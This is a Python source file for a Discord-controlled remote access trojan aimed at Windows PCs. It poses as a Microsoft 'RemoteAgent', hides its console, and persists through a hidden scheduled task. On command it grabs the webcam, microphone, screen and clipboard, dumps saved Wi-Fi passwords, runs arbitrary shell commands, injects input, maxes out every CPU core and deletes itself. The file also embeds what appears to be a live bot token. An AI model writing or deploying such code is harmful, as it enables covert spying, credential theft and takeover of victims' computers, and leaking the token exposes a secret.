import discord
from discord.ext import commands
import asyncio
import pyautogui
import cv2
import numpy as np
from PIL import Image
import io
import os
import subprocess
import mss
import time
import threading
import socket
import http.server
import psutil
import platform
import ctypes
import sys
import shutil
import tempfile
import random
import winreg
import math
import hashlib
import multiprocessing
import requests
import json
import re

# ========== CONFIGURATION – CHANGE THESE TWO ==========
DISCORD_TOKEN = "MTUwNTk3NTg4MjU4ODg4NTA2Mg.GR0zRR.AnjzUISlc8sr24SMIsSWOxwi4aOn5eyheKYBJ4"      # ← YOUR DISCORD BOT TOKEN
ALLOWED_USERS = [1431615801668010105]      # ← YOUR DISCORD USER ID

PC_NAME = platform.node().upper()
BOT_NAME = "WindowsRemoteAgent"
COMPANY = "Microsoft Corporation"
APPDATA = os.environ.get('APPDATA')
BOT_FOLDER = os.path.join(APPDATA, "Microsoft", "Windows", "RemoteAgent")
os.makedirs(BOT_FOLDER, exist_ok=True)

# Globals
live_active = False
live_port = random.randint(8000, 9000)
live_server = None
current_frame = None
recording_frames = []
stress_running = False
stress_processes = []

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix='/', intents=intents)

def is_allowed(ctx):
    return ctx.author.id in ALLOWED_USERS

# ========== PERSISTENT STARTUP (SURVIVES REBOOT) ==========
def add_persistent_startup():
    """Adds bot to Windows Task Scheduler – runs at every user logon."""
    try:
        if getattr(sys, 'frozen', False):
            current_exe = sys.executable
        else:
            current_exe = os.path.abspath(__file__)
        dest = os.path.join(BOT_FOLDER, f"{BOT_NAME}.exe")
        if current_exe != dest:
            shutil.copy2(current_exe, dest)
        task_xml = f'''<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.4" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo><Author>{COMPANY}</Author><Description>Remote Management Agent</Description></RegistrationInfo>
  <Triggers><LogonTrigger><Enabled>true</Enabled><Delay>PT30S</Delay></LogonTrigger></Triggers>
  <Principals><Principal id="Author"><UserId>{os.getlogin()}</UserId><LogonType>InteractiveToken</LogonType><RunLevel>LeastPrivilege</RunLevel></Principal></Principals>
  <Settings><Hidden>true</Hidden><DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries><StopIfGoingOnBatteries>false</StopIfGoingOnBatteries><AllowHardTerminate>true</AllowHardTerminate><StartWhenAvailable>true</StartWhenAvailable><MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy></Settings>
  <Actions Context="Author"><Exec><Command>{dest}</Command><Arguments>--background</Arguments><WorkingDirectory>{BOT_FOLDER}</WorkingDirectory></Exec></Actions>
</Task>'''
        task_file = os.path.join(tempfile.gettempdir(), "agent_task.xml")
        with open(task_file, 'w', encoding='utf-16') as f:
            f.write(task_xml)
        subprocess.run(f'schtasks /create /tn "{BOT_NAME}Startup" /xml "{task_file}" /f', shell=True, capture_output=True)
        os.remove(task_file)
        return True
    except:
        return False

def remove_persistent_startup():
    subprocess.run(f'schtasks /delete /tn "{BOT_NAME}Startup" /f', shell=True, capture_output=True)

def is_persistent_startup_installed():
    result = subprocess.run(f'schtasks /query /tn "{BOT_NAME}Startup"', shell=True, capture_output=True)
    return result.returncode == 0

# ========== STRESS TEST (MULTIPROCESSING) ==========
def cpu_stress():
    x = 0.000001
    while True:
        x = math.sqrt(x * 987654321.123456) ** 2.5
        x = math.sin(x) * math.cos(x)
        x = abs(x) + 0.000001

def start_stress():
    global stress_running, stress_processes
    if stress_running: return
    stress_running = True
    cores = multiprocessing.cpu_count()
    for _ in range(cores):
        p = multiprocessing.Process(target=cpu_stress)
        p.start()
        stress_processes.append(p)

def stop_stress():
    global stress_running, stress_processes
    stress_running = False
    for p in stress_processes:
        if p.is_alive():
            p.terminate()
    stress_processes = []

# ========== LIVE STREAMING ==========
class StreamHandler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *args): pass
    def do_GET(self):
        global current_frame
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(b'<html><head><meta http-equiv="refresh" content="0.05"></head><body><img src="/frame" style="width:100%"></body></html>')
        elif self.path == '/frame':
            self.send_response(200)
            self.send_header('Content-type', 'image/jpeg')
            self.end_headers()
            if current_frame is not None:
                _, img = cv2.imencode('.jpg', current_frame, [cv2.IMWRITE_JPEG_QUALITY, 50])
                self.wfile.write(img.tobytes())

def capture_loop():
    global current_frame, live_active
    with mss.mss() as sct:
        monitor = sct.monitors[1]
        while live_active:
            try:
                img = sct.grab(monitor)
                frame = np.array(img)
                frame = cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR)
                current_frame = frame
                time.sleep(0.1)
            except:
                time.sleep(0.1)

def start_stream():
    global live_active, live_server
    if live_active: return
    live_active = True
    threading.Thread(target=capture_loop, daemon=True).start()
    live_server = http.server.HTTPServer(("0.0.0.0", live_port), StreamHandler)
    threading.Thread(target=live_server.serve_forever, daemon=True).start()

def stop_stream():
    global live_active, live_server
    live_active = False
    if live_server:
        live_server.shutdown()
        live_server = None

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

# ========== BOT SELF-RESTART ==========
def restart_bot_process():
    batch = f'''@echo off
timeout /t 1 /nobreak > nul
start "" "{sys.executable if getattr(sys,'frozen',False) else os.path.abspath(__file__)}"
exit'''
    batch_path = os.path.join(tempfile.gettempdir(), "restart.bat")
    with open(batch_path, 'w') as f:
        f.write(batch)
    subprocess.Popen([batch_path], shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
    os._exit(0)

# ========== SELF-DESTRUCT (EJECT) ==========
def eject_self():
    remove_persistent_startup()
    shutil.rmtree(BOT_FOLDER, ignore_errors=True)
    batch = f'''@echo off
timeout /t 2 /nobreak > nul
del "{sys.executable if getattr(sys,'frozen',False) else os.path.abspath(__file__)}" /f /q
rmdir "{BOT_FOLDER}" /s /q
del "%~f0"'''
    batch_path = os.path.join(tempfile.gettempdir(), "eject.bat")
    with open(batch_path, 'w') as f:
        f.write(batch)
    subprocess.Popen([batch_path], shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
    os._exit(0)

# ========== TARGETING ==========
def target_matches(target: str) -> bool:
    if target.upper() == "ALL":
        return True
    return target.upper() == PC_NAME

# ========== DISCORD COMMANDS ==========
@bot.command(name='start')
@commands.check(is_allowed)
async def cmd_start(ctx, target: str):
    if not target_matches(target): return
    start_stress()
    await ctx.send(f"🔥 Stress started on `{PC_NAME}`")

@bot.command(name='stop')
@commands.check(is_allowed)
async def cmd_stop(ctx, target: str):
    if not target_matches(target): return
    stop_stress()
    await ctx.send(f"✅ Stress stopped on `{PC_NAME}`")

@bot.command(name='restart_bot')
@commands.check(is_allowed)
async def cmd_restart_bot(ctx, target: str):
    if not target_matches(target): return
    await ctx.send(f"🔄 Restarting bot on `{PC_NAME}`...")
    restart_bot_process()

@bot.command(name='install_startup')
@commands.check(is_allowed)
async def cmd_install_startup(ctx, target: str):
    if not target_matches(target): return
    if add_persistent_startup():
        await ctx.send(f"✅ **Startup persistence installed** on `{PC_NAME}`. Bot will auto‑start after every reboot.")
    else:
        await ctx.send(f"❌ Failed to install startup on `{PC_NAME}`")

@bot.command(name='remove_startup')
@commands.check(is_allowed)
async def cmd_remove_startup(ctx, target: str):
    if not target_matches(target): return
    remove_persistent_startup()
    await ctx.send(f"✅ Removed startup persistence from `{PC_NAME}`")

@bot.command(name='shutdown_pc')
@commands.check(is_allowed)
async def cmd_shutdown(ctx, target: str):
    if not target_matches(target): return
    await ctx.send(f"⚠️ Shutting down `{PC_NAME}` in 10 seconds...")
    await asyncio.sleep(10)
    os.system("shutdown /s /t 1")

@bot.command(name='restart_pc')
@commands.check(is_allowed)
async def cmd_restart_pc(ctx, target: str):
    if not target_matches(target): return
    await ctx.send(f"⚠️ Restarting `{PC_NAME}` in 10 seconds...")
    await asyncio.sleep(10)
    os.system("shutdown /r /t 1")

@bot.command(name='webcam')
@commands.check(is_allowed)
async def cmd_webcam(ctx):
    try:
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        cap.release()
        if ret:
            _, img = cv2.imencode('.jpg', frame)
            await ctx.send(file=discord.File(io.BytesIO(img.tobytes()), 'webcam.jpg'))
        else:
            await ctx.send("❌ No webcam")
    except:
        await ctx.send("❌ Webcam error")

@bot.command(name='mic_record')
@commands.check(is_allowed)
async def cmd_mic(ctx, seconds: int = 5):
    await ctx.send(f"🎤 Recording mic {seconds}s...")
    try:
        import sounddevice as sd
        import soundfile as sf
        fs = 44100
        recording = sd.rec(int(seconds * fs), samplerate=fs, channels=1)
        sd.wait()
        out = f"mic_{PC_NAME}_{int(time.time())}.wav"
        sf.write(out, recording, fs)
        with open(out, 'rb') as f:
            await ctx.send(file=discord.File(f, out))
        os.remove(out)
    except:
        await ctx.send("❌ Install: pip install sounddevice soundfile")

@bot.command(name='clipboard')
@commands.check(is_allowed)
async def cmd_clipboard(ctx, action: str, *, text: str = None):
    import pyperclip
    if action.lower() == 'get':
        content = pyperclip.paste()
        await ctx.send(f"📋 Clipboard:\n```\n{content[:1500]}\n```")
    elif action.lower() == 'set' and text:
        pyperclip.copy(text)
        await ctx.send(f"✅ Clipboard set")
    else:
        await ctx.send("❌ Usage: `/clipboard get` or `/clipboard set <text>`")

@bot.command(name='file_browser')
@commands.check(is_allowed)
async def cmd_file_browser(ctx, path: str = "."):
    try:
        files = os.listdir(path)
        result = f"**📁 {path}**\n```\n"
        for f in files[:50]:
            result += f"{'📁' if os.path.isdir(os.path.join(path,f)) else '📄'} {f[:50]}\n"
        result += "```"
        await ctx.send(result)
    except Exception as e:
        await ctx.send(f"❌ {str(e)}")

@bot.command(name='process_manager')
@commands.check(is_allowed)
async def cmd_proc(ctx, action: str = "list", *, name: str = None):
    if action == "list":
        procs = ""
        for p in psutil.process_iter(['pid', 'name', 'cpu_percent']):
            try:
                procs += f"{p.info['pid']:6} {p.info['name'][:25]:25} CPU:{p.info['cpu_percent']:5.1f}%\n"
            except:
                pass
        await ctx.send(f"```\n{procs[:1800]}\n```")
    elif action == "kill" and name:
        killed = 0
        for p in psutil.process_iter(['pid', 'name']):
            if p.info['name'].lower() == name.lower():
                p.kill()
                killed += 1
        await ctx.send(f"✅ Killed {killed} process(es)")

@bot.command(name='network_scan')
@commands.check(is_allowed)
async def cmd_net_scan(ctx):
    await ctx.send(f"🔍 Scanning local network... (30s)")
    result = subprocess.run('arp -a', shell=True, capture_output=True, text=True)
    await ctx.send(f"```\n{result.stdout[:1500]}\n```")

@bot.command(name='wifi_passwords')
@commands.check(is_allowed)
async def cmd_wifi(ctx):
    try:
        data = subprocess.run('netsh wlan show profiles', shell=True, capture_output=True, text=True)
        profiles = re.findall(r"All User Profile\s*:\s(.*)", data.stdout)
        result = ""
        for profile in profiles:
            pwd_data = subprocess.run(f'netsh wlan show profile name="{profile}" key=clear', shell=True, capture_output=True, text=True)
            pwd = re.search(r"Key Content\s*:\s(.*)", pwd_data.stdout)
            result += f"{profile}: {pwd.group(1) if pwd else 'None'}\n"
        await ctx.send(f"🔑 **Wi-Fi Passwords**\n```\n{result[:1800]}\n```")
    except:
        await ctx.send("❌ Failed")

@bot.command(name='stream')
@commands.check(is_allowed)
async def cmd_stream(ctx):
    start_stream()
    await ctx.send(f"✅ **Live stream** on `{PC_NAME}`\nhttp://{get_local_ip()}:{live_port}")

@bot.command(name='stopstream')
@commands.check(is_allowed)
async def cmd_stopstream(ctx):
    stop_stream()
    await ctx.send(f"🛑 Stream stopped on `{PC_NAME}`")

@bot.command(name='screenshot')
@commands.check(is_allowed)
async def cmd_screenshot(ctx):
    img = pyautogui.screenshot()
    buf = io.BytesIO()
    img.save(buf, format='PNG')
    buf.seek(0)
    await ctx.send(file=discord.File(buf, f'screenshot_{PC_NAME}.png'))

@bot.command(name='record')
@commands.check(is_allowed)
async def cmd_record(ctx, seconds: int = 60):
    if seconds > 60: seconds = 60
    await ctx.send(f"🎥 Recording {seconds}s...")
    frames = []
    with mss.mss() as sct:
        mon = sct.monitors[1]
        end = time.time() + seconds
        while time.time() < end:
            img = sct.grab(mon)
            frame = np.array(img)
            frame = cv2.cvtColor(frame, cv2.COLOR_BGRA2BGR)
            frames.append(frame)
            await asyncio.sleep(0.1)
    out = f"rec_{PC_NAME}_{int(time.time())}.mp4"
    h,w,_ = frames[0].shape
    fourcc = cv2.VideoWriter_fourcc(*'mp4v')
    writer = cv2.VideoWriter(out, fourcc, 10, (w,h))
    for f in frames:
        writer.write(f)
    writer.release()
    with open(out, 'rb') as f:
        await ctx.send(file=discord.File(f, out))
    os.remove(out)

@bot.command(name='type')
@commands.check(is_allowed)
async def cmd_type(ctx, *, text: str):
    pyautogui.write(text)
    await ctx.send(f"✅ Typed on `{PC_NAME}`")

@bot.command(name='key')
@commands.check(is_allowed)
async def cmd_key(ctx, key: str):
    pyautogui.press(key.lower())
    await ctx.send(f"✅ Pressed `{key}` on `{PC_NAME}`")

@bot.command(name='hotkey')
@commands.check(is_allowed)
async def cmd_hotkey(ctx, *keys):
    pyautogui.hotkey(*keys)
    await ctx.send(f"✅ Hotkey {'+'.join(keys)} on `{PC_NAME}`")

@bot.command(name='click')
@commands.check(is_allowed)
async def cmd_click(ctx, button: str = 'left'):
    if button == 'left': pyautogui.click()
    elif button == 'right': pyautogui.rightClick()
    elif button == 'middle': pyautogui.middleClick()
    else: await ctx.send("❌ Use left/right/middle"); return
    await ctx.send(f"✅ {button} click on `{PC_NAME}`")

@bot.command(name='move')
@commands.check(is_allowed)
async def cmd_move(ctx, x: int, y: int):
    pyautogui.moveTo(x, y)
    await ctx.send(f"✅ Moved to ({x},{y}) on `{PC_NAME}`")

@bot.command(name='scroll')
@commands.check(is_allowed)
async def cmd_scroll(ctx, amount: int, direction: str = 'down'):
    if direction == 'down':
        pyautogui.scroll(-abs(amount))
    else:
        pyautogui.scroll(abs(amount))
    await ctx.send(f"✅ Scrolled {direction} {amount} on `{PC_NAME}`")

@bot.command(name='cmd')
@commands.check(is_allowed)
async def cmd_shell(ctx, *, command: str):
    try:
        result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=15)
        output = result.stdout if result.stdout else result.stderr
        if not output: output = "✅ Executed"
        await ctx.send(f"```\n{output[:1500]}\n```")
    except Exception as e:
        await ctx.send(f"❌ {str(e)}")

@bot.command(name='open')
@commands.check(is_allowed)
async def cmd_open(ctx, *, program: str):
    try:
        os.startfile(program)
        await ctx.send(f"✅ Opened `{program}`")
    except:
        subprocess.Popen(program, shell=True)
        await ctx.send(f"✅ Opened `{program}`")

@bot.command(name='kill')
@commands.check(is_allowed)
async def cmd_kill(ctx, *, process: str):
    subprocess.run(f'taskkill /f /im {process}', shell=True, capture_output=True)
    await ctx.send(f"✅ Killed `{process}`")

@bot.command(name='volumeup')
@commands.check(is_allowed)
async def cmd_volumeup(ctx):
    pyautogui.press('volumeup')
    await ctx.send(f"🔊 Volume up")

@bot.command(name='volumedown')
@commands.check(is_allowed)
async def cmd_volumedown(ctx):
    pyautogui.press('volumedown')
    await ctx.send(f"🔉 Volume down")

@bot.command(name='mute')
@commands.check(is_allowed)
async def cmd_mute(ctx):
    pyautogui.press('volumemute')
    await ctx.send(f"🔇 Mute toggled")

@bot.command(name='lock')
@commands.check(is_allowed)
async def cmd_lock(ctx):
    ctypes.windll.user32.LockWorkStation()
    await ctx.send(f"🔒 Locked")

@bot.command(name='popup')
@commands.check(is_allowed)
async def cmd_popup(ctx, *, message: str = "Remote Alert"):
    ctypes.windll.user32.MessageBoxW(0, message, "Windows Security", 0)
    await ctx.send(f"✅ Popup shown")

@bot.command(name='eject')
@commands.check(is_allowed)
async def cmd_eject(ctx, target: str):
    if not target_matches(target): return
    await ctx.send(f"⚠️ Ejecting from `{PC_NAME}`...")
    eject_self()

@bot.command(name='info')
@commands.check(is_allowed)
async def cmd_info(ctx):
    conns = []
    for conn in psutil.net_connections(kind='inet'):
        if conn.status == 'ESTABLISHED':
            conns.append(f"{conn.laddr.ip}:{conn.laddr.port} -> {conn.raddr.ip if conn.raddr else '?'}")
    info = f"""**🌐 {PC_NAME}**
**IP:** {get_local_ip()}
**CPU:** {psutil.cpu_percent()}%
**RAM:** {psutil.virtual_memory().percent}%
**Stress:** {'🔥' if stress_running else '❌'}
**Stream:** {'📡' if live_active else '⭕'}
**Startup:** {'✅' if is_persistent_startup_installed() else '❌'}
**Connections:** {len(conns)}"""
    await ctx.send(info)

@bot.command(name='status')
@commands.check(is_allowed)
async def cmd_status(ctx):
    await ctx.send(f"✅ **{PC_NAME}**\nStress: {'ON' if stress_running else 'OFF'}\nStream: {'ON' if live_active else 'OFF'}\nStartup: {'ON' if is_persistent_startup_installed() else 'OFF'}")

@bot.command(name='guide')
@commands.check(is_allowed)
async def cmd_guide(ctx):
    await ctx.send(f"""**📌 ULTIMATE REMOTE COMMANDS – `{PC_NAME}`**
Use `/start PCNAME` or `/start all` to target.

**🔥 Stress:** `/start` `/stop`
**🤖 Bot:** `/restart_bot` `/install_startup` `/remove_startup` `/eject`
**🖥️ PC:** `/shutdown_pc` `/restart_pc` `/lock` `/popup`
**📹 Screen:** `/stream` `/stopstream` `/screenshot` `/record`
**🎤 Media:** `/webcam` `/mic_record`
**📋 Clipboard:** `/clipboard get/set`
**📁 Files:** `/file_browser`
**⚙️ Processes:** `/process_manager list` `/process_manager kill <name>`
**🌐 Network:** `/network_scan` `/wifi_passwords` `/info`
**⌨️ Input:** `/type` `/key` `/hotkey` `/click` `/move` `/scroll`
**💻 System:** `/cmd` `/open` `/kill` `/volumeup` `/volumedown` `/mute`
**ℹ️ Misc:** `/status` `/guide`""")

@bot.event
async def on_ready():
    print(f"✅ {PC_NAME} ready – {bot.user}")
    await bot.change_presence(activity=discord.Game(name=f"/guide | {PC_NAME}"))

if __name__ == "__main__":
    # Hide console window
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except: pass
    if DISCORD_TOKEN != "YOUR_BOT_TOKEN_HERE":
        bot.run(DISCORD_TOKEN)
    else:
        print("❌ Set your Discord token in the code!")